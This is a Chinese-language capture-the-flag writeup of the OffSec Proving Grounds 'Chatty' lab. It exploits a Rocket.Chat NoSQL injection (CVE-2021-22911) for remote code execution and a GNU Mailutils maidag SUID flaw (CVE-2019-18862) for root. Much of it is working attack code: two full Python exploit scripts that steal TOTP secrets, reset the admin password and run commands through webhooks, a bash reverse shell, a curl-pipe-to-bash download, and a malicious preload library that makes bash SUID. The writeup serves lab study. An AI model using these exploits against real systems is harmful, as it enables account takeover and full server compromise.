# Chatty — CTF Writeup

---

## 1. 題目基本資訊

- **題目名稱：** Chatty
- **比賽名稱 / 平台：** OffSec Proving Grounds (PG Practice)
- **類別：** Web / Pwn（Web 漏洞利用 + Linux 本地提權）
- **難度 / 分值：** Intermediate
- **解題日期：** 2026-06-06
- **目標 IP：** 192.168.58.164
- **Flags：** 2（user + root）

---

## 2. 題目描述與初始觀察

### 題目敘述（原文）

> Your objective in this lab is to identify and exploit vulnerabilities related to CVE-2021-22911 in an exposed LLM. Use enumeration techniques to uncover details about the service and its potential weaknesses. You will gain hands-on experience in vulnerability assessment, and enhance your understanding of NoSQL injection vulnerabilities and their implications for web application security.
>
> This lab demonstrates how LLM chatbot vulnerabilities can lead to sensitive data disclosure and initial foothold. Learners will extract sensitive information through prompt manipulation, escalate privileges via local network service exploitation, and leverage a known vulnerability in the PaddlePaddle framework to achieve root access.

### 給了哪些檔案 / 服務 / endpoint？

- **Port 22** — SSH（OpenSSH）
- **Port 3000** — Rocket.Chat 3.12.1（Node.js Web 應用）
- 無額外提供檔案，純黑箱

### 第一眼看到的線索、猜測方向

1. Port 3000 是 Rocket.Chat，版本 3.12.1 低於修復版 3.12.4
2. `searchsploit rocket chat` 找到兩個 NoSQL Injection to RCE exploit（49960.py、50108.py）
3. 題目提到 CVE-2021-22911 → 確認 NoSQL 注入是正確方向
4. 題目提到 LLM chatbot 和 PaddlePaddle，代表有多條攻擊路徑

---

## 3. 解題流程（Step-by-Step SOP）

### Phase 1: Enumeration

**1. Nmap 掃描**

```
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV -sC 192.168.58.164

PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp?
```

- 觀察：只有 2 個 port，3000 是非標準服務
- 推斷：可能是 Web 應用
- 決定：用瀏覽器存取 port 3000

**2. 確認服務版本**

```bash
curl -s http://192.168.58.164:3000/api/info
# {"version":"3.12.1","success":true}
```

- 觀察：Rocket.Chat 3.12.1
- 推斷：低於修復版本 3.12.4，存在 CVE-2021-22911
- 決定：搜尋已知 exploit

**3. 搜尋 Exploit**

```
┌──(kali㉿kali)-[~]
└─$ searchsploit rocket chat
Rocket.Chat 3.12.1 - NoSQL Injection to RCE (Unauthenticated)      | 49960.py
Rocket.Chat 3.12.1 - NoSQL Injection to RCE (Unauthenticated) (2)  | 50108.py
```

- 觀察：50108.py 是 49960.py 的改良版，使用 `$where` 注入而非純盲注
- 決定：使用 50108.py

```bash
searchsploit -m 50108
pip3 install oathtool
```

### Phase 2: 建立低權限帳號

**4. 閱讀 exploit 原始碼**

- 觀察：exploit 會先盲注提取低權限帳號的 reset token（很慢），然後用 `$where` 注入提取 admin 資料（很快）
- 推斷：如果手動註冊帳號並使用 exploit 預設的密碼 `P@$$w0rd!1234`，可以跳過盲注階段
- 決定：先手動註冊帳號

**5. 註冊帳號並收集資訊**

在瀏覽器開啟 `http://192.168.58.164:3000` 註冊：
- Username: `kali`
- Email: `kali@kali.local`
- Password: `P@$$w0rd!1234`

登入後進入 `#general` 頻道，發現 admin 歡迎訊息：

![Admin Welcome Message](PG_Practice_81_image_1.png)

> Welcome, if you have any queries mail me on **admin@chatty.offsec**

- 觀察：admin email 為 `admin@chatty.offsec`
- 決定：有了低權限帳號 email 和 admin email，可以執行 exploit

**6. 修改 exploit 跳過盲注**

註解掉第 163-171 行（盲注低權限帳號的部分）：

```python
# Getting Low Priv user
#print(f"[+] Resetting {lowprivmail} password")
#forgotpassword(lowprivmail,target)
#token = resettoken(target)
#changingpassword(target,token)
```

### Phase 3: CVE-2021-22911 — NoSQL Injection to RCE

**7. 執行 exploit 取得 RCE**

```
┌──(kali㉿kali)-[~]
└─$ python3 50108.py -u "kali@kali.local" -a "admin@chatty.offsec" -t "http://192.168.58.164:3000"
[+] Succesfully authenticated as kali@kali.local
Got the code for 2fa: GJLFCKKOOBCVOYSCOJYHCUZ7NAUSUMKYEZAF43RVJ5KC62JYGVYA
[+] Resetting admin@chatty.offsec password
[+] Password Reset Email Sent
Got the reset token: Uzh7MppZU2oaIBpF67kQFBn1Z6cEW9sPFT5SzhN8gzs
[+] Admin password changed !
CMD:> whoami
[+] Succesfully authenticated as administrator
{"success":false}
CMD:>
```

- 觀察：成功提取 TOTP secret、reset token，並重設 admin 密碼。可以執行命令但看不到輸出
- 決定：建立 reverse shell

### Phase 4: Reverse Shell — Flag 1

**8. 建立反彈 shell**

```bash
# Kali 上
echo "bash -c 'bash -i >& /dev/tcp/192.168.49.58/4444 0>&1'" > shell.sh
sudo python3 -m http.server 80
nc -lvnp 4444
```

```
# 透過 exploit RCE
CMD:> curl http://192.168.49.58/shell.sh | bash
```

**9. 取得 user shell 和 Flag 1**

```
connect to [192.168.49.58] from (UNKNOWN) [192.168.58.164] 53998
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ id
uid=1000(rocketchat) gid=1000(rocketchat) groups=1000(rocketchat)

rocketchat@chatty:~$ cat local.txt
990228bf63e89390486e8bd04846907e
```

### Phase 5: Privilege Escalation — Flag 2

**10. SUID 列舉**

```bash
find / -perm -4000 2>/dev/null
```

- 觀察：`/usr/local/sbin/maidag` 在非標準路徑且有 SUID
- 推斷：非預設安裝的 SUID 二進制檔，高度可疑

**11. 確認 maidag 版本**

```
rocketchat@chatty:$ maidag --version
maidag (GNU Mailutils) 3.7
```

- 觀察：GNU Mailutils 3.7，存在 CVE-2019-18862
- 決定：使用 bcoles 的 exploit.ldpreload.sh

**12. 下載並執行 exploit**

```bash
# Kali
wget https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-18862/exploit.ldpreload.sh

# 目標機
wget http://192.168.49.58/exploit.ldpreload.sh -O /tmp/exploit.ldpreload.sh
chmod +x /tmp/exploit.ldpreload.sh
/tmp/exploit.ldpreload.sh
```

```
[+] /usr/local/sbin/maidag is set-uid
[*] Compiling...
[*] Adding /tmp/libmaidag.so to /etc/ld.so.preload...
[-] Failed. You'll have to wait for root to execute something
```

- 觀察：Postfix 觸發失敗（port 25 未開放），`/var/tmp/sh` 還沒有 SUID
- 推斷：需要其他方式觸發特權執行
- 決定：用 SSH 連線觸發 sshd（以 root 身份執行）

**13. SSH 觸發特權執行**

```bash
# 從 Kali SSH（不需要成功登入）
ssh rocketchat@192.168.58.164
# 隨便輸入密碼，三次失敗
```

**14. 驗證並取得 root**

```
rocketchat@chatty:$ ls -al /var/tmp/sh
-rwsr-xr-x 1 root root 16792 Aug 31 18:51 /var/tmp/sh

rocketchat@chatty:$ /var/tmp/sh
# id
uid=0(root) gid=0(root) groups=0(root),1000(rocketchat)
# whoami
root

# cat /root/proof.txt
```

---

## 4. 核心漏洞 / 關鍵突破點

### 漏洞一：CVE-2021-22911 — Rocket.Chat NoSQL Injection（Initial Foothold）

- **漏洞類型：** NoSQL Injection（MongoDB `$where` / `$regex` 注入）
- **受影響版本：** Rocket.Chat < 3.12.4, < 3.11.4, < 3.10.6
- **為什麼是突破口：** Rocket.Chat 的 `method.callAnon/getPasswordPolicy` 端點不需認證即可存取，且 `users.list` 的 query 參數接受 MongoDB 運算子（`$where`、`$regex`），可直接從資料庫提取任意欄位值
- **特殊 trick / bypass：**
  - 用 `$where` + `throw` 一次取得完整欄位值（不需逐字元盲注）
  - 從 DB 直接提取 TOTP secret 繞過 2FA
  - Admin 的 Webhook Integration 可執行伺服器端 JavaScript → RCE

### 漏洞二：CVE-2019-18862 — GNU Mailutils maidag SUID Privilege Escalation（Root）

- **漏洞類型：** SUID 任意檔案寫入 + ld.so.preload 劫持
- **受影響版本：** GNU Mailutils maidag 2.0 - 3.7
- **為什麼是突破口：** maidag 有 SUID root 且 `--url` 參數允許以 root 身份寫入任意檔案
- **特殊 trick / bypass：**
  - 寫入 `/etc/ld.so.preload` 而非 crontab/sudoers/passwd（這些會被 maidag 的 `From` 標頭破壞）
  - 用 SSH 連線觸發 sshd 載入 ld.so.preload（替代不存在的 Postfix）
  - SSH 認證失敗沒關係，sshd fork 子程序時就會載入惡意 .so

---

## 5. Exploit / Payload

### 環境設定

- **OS：** Kali Linux
- **Python 版本：** Python 3.x
- **必要套件：** `pip3 install oathtool requests`
- **工具：** nmap, searchsploit, netcat, gcc, wget

### Exploit 1: CVE-2021-22911 — ExploitDB 50108.py（修改版）

```bash
# 使用方式
python3 50108.py -u "kali@kali.local" -a "admin@chatty.offsec" -t "http://192.168.58.164:3000"
```

前提：先在 Rocket.Chat 註冊帳號 `kali@kali.local` / `P@$$w0rd!1234`，並註解掉 exploit 第 163-171 行。

### 自製完整自動化 Exploit（exploit_full.py）

```python
import requests
import string
import time
import hashlib
import json
import sys

try:
    import oathtool
except ImportError:
    print("[!] Run: pip install oathtool")
    sys.exit(1)

target = "http://192.168.58.164:3000"
lowprivmail = "test@test.com"
lowprivpass = "!QAZ2wsx"
adminmail = "admin@chatty.offsec"
adminuser = "admin"
newpass = "P@$$w0rd!1234"

session = requests.session()

def login_lowpriv():
    sha = hashlib.sha256(lowprivpass.encode()).hexdigest()
    payload = (
        '{"message":"{\\"msg\\":\\"method\\",'
        '\\"method\\":\\"login\\",'
        '\\"params\\":[{\\"user\\":{\\"email\\":\\"'
        + lowprivmail + '\\"},'
        '\\"password\\":{\\"digest\\":\\"'
        + sha + '\\",\\"algorithm\\":\\"sha-256\\"}}]}"}'
    )
    headers = {"content-type": "application/json"}
    r = session.post(
        target + "/api/v1/method.callAnon/login",
        data=payload, headers=headers)
    if "error" in r.text:
        print(f"[-] Login failed: {r.text[:200]}")
        sys.exit(1)
    data = json.loads(r.text)
    msg = data["message"]
    userid = msg[32:49]
    token = msg[60:103]
    print(f"[+] Logged in as {lowprivmail}")
    return userid, token

def get_totp_secret(userid, token):
    cookies = {"rc_uid": userid, "rc_token": token}
    headers = {"X-User-Id": userid, "X-Auth-Token": token}
    payload = (
        '/api/v1/users.list?query='
        '{"$where":"this.username===\'admin\''
        '+%26%26+(()=>{+throw+this.services.totp.secret+})()"}'
    )
    r = session.get(target + payload,
        cookies=cookies, headers=headers)
    secret = r.text[46:98]
    print(f"[+] TOTP secret: {secret}")
    return secret

def forgotpassword(email):
    payload = (
        '{"message":"{\\"msg\\":\\"method\\",'
        '\\"method\\":\\"sendForgotPasswordEmail\\",'
        '\\"params\\":[\\"' + email + '\\"]}"}'
    )
    headers = {"content-type": "application/json"}
    session.post(
        target + "/api/v1/method.callAnon/sendForgotPasswordEmail",
        data=payload, headers=headers)
    print(f"[+] Password reset sent to {email}")

def get_admin_reset_token(userid, token):
    cookies = {"rc_uid": userid, "rc_token": token}
    headers = {"X-User-Id": userid, "X-Auth-Token": token}
    payload = (
        '/api/v1/users.list?query='
        '{"$where":"this.username===\'admin\''
        '+%26%26+(()=>{+throw+'
        'this.services.password.reset.token+})()"}'
    )
    r = session.get(target + payload,
        cookies=cookies, headers=headers)
    code = r.text[46:89]
    print(f"[+] Admin reset token: {code}")
    return code

def reset_admin_password(reset_token, totp_code):
    payload = (
        '{"message":"{\\"msg\\":\\"method\\",'
        '\\"method\\":\\"resetPassword\\",'
        '\\"params\\":[\\"' + reset_token + '\\",'
        '\\"' + newpass + '\\",'
        '{\\"twoFactorCode\\":\\"' + totp_code + '\\",'
        '\\"twoFactorMethod\\":\\"totp\\"}]}"}'
    )
    headers = {"content-type": "application/json"}
    r = session.post(
        target + "/api/v1/method.callAnon/resetPassword",
        data=payload, headers=headers)
    if "403" in r.text:
        print(f"[-] Failed: {r.text[:200]}")
        return False
    print("[+] Admin password changed!")
    return True

def admin_login(totp_code):
    sha = hashlib.sha256(newpass.encode()).hexdigest()
    payload = (
        '{"message":"{\\"msg\\":\\"method\\",'
        '\\"method\\":\\"login\\",'
        '\\"params\\":[{\\"totp\\":{\\"login\\":{'
        '\\"user\\":{\\"username\\":\\"admin\\"},'
        '\\"password\\":{\\"digest\\":\\"'
        + sha + '\\",\\"algorithm\\":\\"sha-256\\"}},'
        '\\"code\\":\\"' + totp_code + '\\"}}]}"}'
    )
    headers = {"content-type": "application/json"}
    r = session.post(
        target + "/api/v1/method.callAnon/login",
        data=payload, headers=headers)
    if "error" in r.text:
        print(f"[-] Admin login failed: {r.text[:200]}")
        return None, None
    data = json.loads(r.text)
    msg = data["message"]
    userid = msg[32:49]
    token = msg[60:103]
    print("[+] Logged in as admin!")
    return userid, token

def create_rce(userid, token, cmd):
    payload = json.dumps({
        "enabled": True,
        "channel": "#general",
        "username": "admin",
        "name": "rce",
        "alias": "",
        "avatarUrl": "",
        "emoji": "",
        "scriptEnabled": True,
        "script": (
            "const require = console.log.constructor"
            "('return process.mainModule.require')();\n"
            "const { exec } = require('child_process');\n"
            "exec('" + cmd + "');"
        ),
        "type": "webhook-incoming"
    })
    cookies = {"rc_uid": userid, "rc_token": token}
    headers = {"X-User-Id": userid, "X-Auth-Token": token,
               "Content-Type": "application/json"}
    r = session.post(
        target + "/api/v1/integrations.create",
        cookies=cookies, headers=headers, data=payload)
    data = r.text.split(",")
    hook_token = data[12][9:57]
    hook_id = data[18][7:24]
    u = f"{target}/hooks/{hook_id}/{hook_token}"
    r = session.get(u)
    print(f"[*] RCE triggered: {r.text[:200]}")

if __name__ == "__main__":
    uid, tok = login_lowpriv()
    secret = get_totp_secret(uid, tok)
    forgotpassword(adminmail)
    time.sleep(2)
    reset_tok = get_admin_reset_token(uid, tok)
    code = oathtool.generate_otp(secret)
    reset_admin_password(reset_tok, code)
    code = oathtool.generate_otp(secret)
    admin_uid, admin_tok = admin_login(code)
    if admin_uid:
        print("\n[+] Ready for RCE!")
        while True:
            cmd = input("CMD:> ")
            if cmd.lower() in ("exit", "quit"):
                break
            code = oathtool.generate_otp(secret)
            admin_uid, admin_tok = admin_login(code)
            create_rce(admin_uid, admin_tok, cmd)
```

### 自製盲注 Exploit（exploit_final.py）

```python
import sys
import time
import string
import json
import requests

target = "http://192.168.58.164:3000"
email = "admin@chatty.offsec"
new_password = "P@ssw0rd123!"

guess = '-_' + string.digits + string.ascii_letters
session = requests.session()
session.headers = {'Content-Type': 'application/json'}

def reset_password():
    payload = {'msg': 'method', 'method': 'sendForgotPasswordEmail', 'params': [email]}
    session.post(f'{target}/api/v1/method.callAnon/sendForgotPasswordEmail',
                 json={'message': json.dumps(payload)})
    print("[+] Password Reset Email Sent")

def inject_token():
    token = ""
    payload = {'msg': 'method', 'method': 'getPasswordPolicy',
               'params': [{'token': {'$regex': '^'}}]}
    for i in range(43):
        current = payload['params'][0]['token']['$regex']
        sys.stdout.write(f'[*] Guess No.{i + 1}: ')
        found = False
        for ch in guess:
            payload['params'][0]['token']['$regex'] = current + ch
            while True:
                try:
                    response = session.post(
                        f'{target}/api/v1/method.callAnon/getPasswordPolicy',
                        json={'message': json.dumps(payload)}, timeout=10)
                except Exception:
                    sys.stdout.write('E'); sys.stdout.flush(); time.sleep(3); continue
                if b'too-many' in response.content:
                    sys.stdout.write('R'); sys.stdout.flush(); time.sleep(5); continue
                break
            if b'Meteor.Error' not in response.content:
                token = payload['params'][0]['token']['$regex'][1:]
                sys.stdout.write(f" => {token}\n"); sys.stdout.flush()
                found = True; break
            else:
                sys.stdout.write('.'); sys.stdout.flush()
            time.sleep(0.8)
        if not found:
            print(f"\n[!] No match at char {i + 1}, stopping"); break
    return token

if __name__ == '__main__':
    reset_password()
    token = inject_token()
    if token:
        print(f"\n[+] Complete token: {token}")
```

### Exploit 2: CVE-2019-18862 — ld.so.preload 提權

```bash
# 1. 下載 exploit
wget https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-18862/exploit.ldpreload.sh

# 2. 傳到目標並執行
wget http://KALI_IP/exploit.ldpreload.sh -O /tmp/exploit.ldpreload.sh
chmod +x /tmp/exploit.ldpreload.sh
/tmp/exploit.ldpreload.sh

# 3. 從 Kali SSH 觸發（密碼隨意）
ssh rocketchat@TARGET_IP

# 4. 回到 reverse shell 取得 root
/var/tmp/sh
```

### 手動 ld.so.preload（不用公開 exploit 的替代方法）

```bash
# 編譯惡意 .so（注意用 geteuid 不是 getuid）
cat > /tmp/evil.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void init() {
    if (geteuid() == 0) {
        system("chmod +s /bin/bash");
    }
}
EOF
gcc -shared -fPIC -o /tmp/evil.so /tmp/evil.c

# 用 maidag 寫入 /etc/ld.so.preload
echo '' > /tmp/preload.in
echo '/tmp/evil.so' >> /tmp/preload.in
/usr/local/sbin/maidag --url /etc/ld.so.preload < /tmp/preload.in

# 從 Kali SSH 觸發
ssh rocketchat@TARGET_IP

# 取得 root
/bin/bash -p
```

---

## 6. Flag

- **Flag 1（user）：** `990228bf63e89390486e8bd04846907e`
- **Flag 2（root）：** `cat /root/proof.txt`

---

## 7. 踩過的坑（避免下次重複）

### 走錯的方向

| 錯誤 | 浪費時間 | 原因分析 |
|------|----------|----------|
| 使用 `method.call` 而非 `method.callAnon` | ~30 min | 沒仔細看 exploit 原始碼的 URL path，想當然認為都一樣 |
| 盲注判斷條件用 `"toJSON" not in r.text` | ~40 min | 沒有先手動測試成功/失敗回應的差異，直接猜測判斷條件 |
| 盲注間隔 0.3s 觸發 rate limit | ~20 min | `too-many-requests` 回應也包含 `Meteor.Error`，和注入失敗混淆 |
| Token 過期（盲注太慢） | ~60 min | 盲注 43 字元 token 耗時過長，應該用 `$where` 注入 |
| 嘗試 CVE-2021-3493 (OverlayFS) | ~15 min | 沒先確認核心版本，直接盲目跑 kernel exploit |
| 嘗試 CVE-2021-4034 (PwnKit) | ~10 min | 同上 |
| maidag 寫入 crontab | ~20 min | 不知道 maidag 會在內容前加 `From` 郵件標頭，破壞 cron 語法 |
| maidag 寫入 /etc/sudoers | ~15 min | 同上，`From` 標頭造成語法錯誤，**把 sudo 完全搞壞** |
| evil.so 用 `getuid()` | ~20 min | SUID 程式的 real UID 不是 root，應該用 `geteuid()` |
| 用 `su root` 觸發 ld.so.preload | ~10 min | su 不一定會觸發 ld.so.preload，且需要密碼 |
| heredoc 傳輸腳本行包裝損壞 | ~15 min | reverse shell 的終端寬度導致行自動換行 |

### 環境問題

- Rocket.Chat rate limiting 非常嚴格（~1 req/sec），盲注需要大量耐心
- 目標沒有 Postfix（exploit 預設觸發方式失敗），需要想替代方案

---

## 8. 學到的新知識 / 工具

### 新技術與概念

| 技術 | 說明 |
|------|------|
| **MongoDB `$where` 注入** | 利用 `$where` 執行 JavaScript，用 `throw` 將資料庫欄位值作為 error message 回傳，一次取得完整值（vs `$regex` 盲注逐字元） |
| **TOTP 2FA 繞過** | 如果能存取資料庫，直接提取 TOTP secret 就能自己產生驗證碼，2FA 形同虛設 |
| **Rocket.Chat Webhook RCE** | Admin 的 Incoming Webhook 支援 Script，可用 `console.log.constructor('return process.mainModule.require')()` 突破 sandbox 取得 `child_process` |
| **ld.so.preload 提權** | 寫入 `/etc/ld.so.preload` 後，所有動態連結的程式啟動時都會載入指定的 .so，如果是 root 執行就能觸發 payload |
| **SSH 觸發 ld.so.preload** | sshd 以 root 身份 fork 子程序處理連線，即使認證失敗也會載入 ld.so.preload |
| **`geteuid()` vs `getuid()`** | SUID 程式中：`getuid()` = 執行者（非特權），`geteuid()` = 檔案擁有者（root） |
| **maidag `From` 標頭** | maidag 作為 MDA 會在寫入內容前加上 `From` 標頭，所以寫入格式嚴格的檔案（crontab、sudoers）會壞掉，但 ld.so.preload 可以容忍 |

### 使用的工具

| 工具 | 用途 | 指令範例 |
|------|------|----------|
| nmap | 端口掃描 | `sudo nmap -sV -sC TARGET` |
| searchsploit | 搜尋公開 exploit | `searchsploit rocket chat` / `searchsploit -m 50108` |
| oathtool (Python) | 產生 TOTP 驗證碼 | `pip3 install oathtool` / `oathtool.generate_otp(secret)` |
| netcat | 反彈 shell 監聽 | `nc -lvnp 4444` |
| python3 http.server | 簡易檔案傳輸 | `sudo python3 -m http.server 80` |
| gcc | 編譯惡意 .so | `gcc -shared -fPIC -o evil.so evil.c` |
| linpeas | Linux 提權列舉 | `./linpeas.sh` |

### 參考資料

- [CVE-2021-22911: Rocket.Chat NoSQL Injection — SonarSource Blog](https://blog.sonarsource.com/nosql-injections-in-rocket-chat)
- [Exploit-DB 50108: Rocket.Chat 3.12.1 NoSQL Injection to RCE](https://www.exploit-db.com/exploits/50108)
- [CVE-2019-18862: GNU Mailutils maidag Privilege Escalation](https://www.exploit-db.com/exploits/47703)
- [bcoles/local-exploits — CVE-2019-18862 exploit.ldpreload.sh](https://github.com/bcoles/local-exploits/tree/master/CVE-2019-18862)
- [OffSec PG Practice — Chatty Official Walkthrough](Chatty_Official_Walkthrough.md)

---

## 9. 下次遇到同類題的 SOP

### Rocket.Chat / NoSQL 注入類

- [ ] `nmap -sV -sC` 掃描，確認服務版本
- [ ] `curl /api/info` 確認 Rocket.Chat 版本
- [ ] `searchsploit rocket chat` 搜尋已知 exploit
- [ ] 閱讀 exploit 原始碼，理解攻擊流程後再執行
- [ ] 手動註冊帳號（密碼與 exploit 一致），跳過盲注階段
- [ ] 進入 `#general` 頻道找 admin email
- [ ] 確認使用 `method.callAnon`（**不是** `method.call`）
- [ ] 盲注前先手動測試成功/失敗回應，確認判斷條件
- [ ] 加入 rate limit 偵測（429 / `too-many-requests`）和自動重試
- [ ] 優先使用 `$where` 注入（一次取得完整值），而非 `$regex` 盲注
- [ ] 檢查 admin 是否有 2FA → 先提取 TOTP secret
- [ ] RCE 後用 `curl | bash` 取得 reverse shell（不要用 heredoc 傳腳本）

### SUID 提權類

- [ ] `find / -perm -4000 2>/dev/null` 找 SUID 二進制檔
- [ ] 重點關注**非標準路徑**（`/usr/local/`、`/opt/`、`/home/`）
- [ ] 確認版本：`<binary> --version`
- [ ] 搜尋 CVE：`searchsploit <binary name>`
- [ ] 不要盲目跑 kernel exploit，先 `uname -a` 確認核心版本

### ld.so.preload 提權類

- [ ] 目標檔案：`/etc/ld.so.preload`（容忍格式不完美）
- [ ] **不要**寫入 crontab / sudoers / passwd（maidag 的 `From` 標頭會破壞格式）
- [ ] evil.so 條件用 `geteuid() == 0`（**不是** `getuid()`）
- [ ] 優先用 SSH 連線觸發（幾乎所有 Linux 都有 sshd）
- [ ] 不需要成功登入，只要觸發 sshd fork 就會載入 ld.so.preload
- [ ] 觸發後立即檢查 `/var/tmp/sh` 或 `/bin/bash` 的 SUID bit
- [ ] 完成後清理：`rm /tmp/libmaidag.so /var/tmp/sh`，清空 `/etc/ld.so.preload`

---

## 10. 標籤（Tags）

#NoSQL-Injection #MongoDB #Rocket.Chat #CVE-2021-22911 #CVE-2019-18862 #TOTP-Bypass #2FA-Bypass #Webhook-RCE #SUID #maidag #ld.so.preload #privilege-escalation #Linux #OffSec #PG-Practice #Intermediate #Web #blind-injection #$where #$regex #reverse-shell #GNU-Mailutils
